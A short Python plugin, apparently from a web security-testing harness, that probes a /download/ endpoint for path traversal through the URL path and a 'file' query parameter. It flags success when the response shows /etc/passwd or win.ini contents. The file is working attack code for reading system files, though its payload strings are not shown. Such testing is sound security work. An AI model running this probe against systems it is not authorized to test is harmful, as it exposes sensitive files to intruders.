KEY = "path"
SHARED_SESSION = False


def run(attacker):
    attacker._start_clock()
    payloads = attacker.payloads(KEY)

    # Probar tanto la ruta como el query param (Flask colapsa `..` en path).
    def _attempts():
        for p in payloads:
            yield f"{attacker.base_url}/download/{p}", p
        for p in payloads:
            yield f"{attacker.base_url}/download/?file={p}", p

    for url, payload in _attempts():
        r = attacker._get(url)
        if r is None:
            continue
        text = r.text or ""
        tlow = text.lower()
        if ("root:x:" in text or "root:!" in text
                or "[fonts]" in tlow or "[extensions]" in tlow):
            return attacker._ok(
                KEY, url, payload=payload,
                snippet=text[:200],
                description="Lectura de archivos del sistema via ../",
                evidence={"http_status": r.status_code,
                          "matched": "passwd" if "root:" in text else "win.ini"},
            )
    return attacker._fail(KEY, f"{attacker.base_url}/download/",
                          payload=payloads[0])
